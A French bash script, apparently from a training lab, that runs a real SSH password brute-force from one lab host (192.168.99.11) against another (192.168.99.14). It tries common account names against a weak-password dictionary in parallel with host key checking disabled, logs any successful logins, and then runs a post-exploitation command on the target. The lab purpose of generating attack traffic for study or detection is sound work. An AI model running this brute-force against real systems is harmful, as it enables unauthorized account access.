#!/bin/bash
# 02-simuler-bruteforce.sh — force brute SSH réelle depuis lab-linux-01 (192.168.99.11)
# vers lab-linux-04 (192.168.99.14). À exécuter sur lab-linux-01.
# Usage : 02-simuler-bruteforce.sh [dictionnaire] [fichier-mot-de-passe-victime]
set -uo pipefail

CIBLE="${CIBLE:-192.168.99.14}"
LISTE="${1:-/tmp/liste-mots-de-passe-test.txt}"
SECRET="${2:-/tmp/.503-pass}"
LOG=/tmp/02-simulation-bruteforce.txt
USERS=(root admin oracle postgres ubuntu test support stagiaire victime deploy)

: > "$LOG"
log() { echo "$*" | tee -a "$LOG"; }

log "== Simulation de force brute SSH · $(date -Is) =="
log "  attaquant : $(hostname) ($(hostname -I 2>/dev/null | awk '{print $1}'))"
log "  cible     : $CIBLE:22"
log

if [ ! -s "$LISTE" ]; then
  log "ERREUR : dictionnaire introuvable : $LISTE"
  exit 1
fi

# Dictionnaire de travail : mots de passe faibles + (si fourni) le mot de passe
# aléatoire de « victime », sans jamais l'afficher ni l'écrire dans le journal.
TMPLIST=$(mktemp /tmp/liste-503.XXXXXX)
chmod 600 "$TMPLIST"
grep -v '^[[:space:]]*#' "$LISTE" | sed '/^[[:space:]]*$/d' > "$TMPLIST"
NB_FAIBLES=$(grep -c . "$TMPLIST")
if [ -s "$SECRET" ]; then
  tr -d '\r\n' < "$SECRET" >> "$TMPLIST"
  printf '\n' >> "$TMPLIST"
  NB_MDP=$((NB_FAIBLES + 1))
  log "  dictionnaire : $NB_FAIBLES mots de passe faibles + 1 secret aléatoire de test"
else
  NB_MDP=$NB_FAIBLES
  log "  dictionnaire : $NB_FAIBLES mots de passe faibles (pas de secret de test fourni)"
fi
log "  comptes ciblés : ${#USERS[@]} (${USERS[*]})"
log "  total tentatives prévues : $(( ${#USERS[@]} * NB_MDP ))"
log

ASK=$(mktemp /tmp/ask-503.XXXXXX)
cat > "$ASK" <<'ASKEOF'
#!/bin/bash
printf '%s\n' "$SSHPASS"
ASKEOF
chmod 700 "$ASK"
export SSH_ASKPASS="$ASK" SSH_ASKPASS_REQUIRE=force DISPLAY=:0

essai() {
  local u="$1" p="$2"
  SSHPASS="$p" timeout 8 setsid -w ssh \
    -o PreferredAuthentications=password -o PubkeyAuthentication=no \
    -o KbdInteractiveAuthentication=no -o NumberOfPasswordPrompts=1 \
    -o ConnectTimeout=3 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o LogLevel=ERROR "$u@$CIBLE" true >/dev/null 2>&1
}

SUCCES_FILE=$(mktemp /tmp/succes-503.XXXXXX)
DEBUT=$(date -u +%s)
JOBS=0
for u in "${USERS[@]}"; do
  (
    while IFS= read -r p; do
      [ -z "$p" ] && continue
      if essai "$u" "$p"; then
        printf '%s %s\n' "$u" "$(date -u '+%Y-%m-%dT%H:%M:%SZ')" >> "$SUCCES_FILE"
      fi
    done < "$TMPLIST"
  ) &
  JOBS=$((JOBS + 1))
  if [ "$JOBS" -ge 10 ]; then
    wait
    JOBS=0
  fi
done
wait
FIN=$(date -u +%s)

NB_SUCCES=$(wc -l < "$SUCCES_FILE")
NB_ECHECS=$(( ${#USERS[@]} * NB_MDP - NB_SUCCES ))
log "-- Phase 1 : $(( ${#USERS[@]} * NB_MDP )) tentatives en $((FIN - DEBUT)) s --"
log "  échecs : $NB_ECHECS · succès : $NB_SUCCES"
if [ "$NB_SUCCES" -gt 0 ]; then
  while read -r u t; do
    log "  SUCCES : compte '$u' authentifié par mot de passe depuis $(hostname -I | awk '{print $1}') à $t"
  done < "$SUCCES_FILE"
  log "  (le mot de passe ayant réussi est l'entrée secrète générée par 01-preparer-cible.sh)"
fi
log

if [ "$NB_SUCCES" -gt 0 ]; then
  log "-- Commande post-exploitation exécutée sur la cible avec la session obtenue --"
  MOT=$(tail -1 "$TMPLIST")
  SSHPASS="$MOT" timeout 10 setsid -w ssh \
    -o PreferredAuthentications=password -o PubkeyAuthentication=no \
    -o KbdInteractiveAuthentication=no -o NumberOfPasswordPrompts=1 \
    -o ConnectTimeout=3 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o LogLevel=ERROR victime@$CIBLE 'id; hostname; echo "session ouverte par authentification par mot de passe"' 2>&1 \
    | sed 's/^/  /' | tee -a "$LOG"
  unset MOT
fi

rm -f "$ASK" "$TMPLIST" "$SUCCES_FILE"
log
log "== Fin de la simulation · $(date -Is) =="
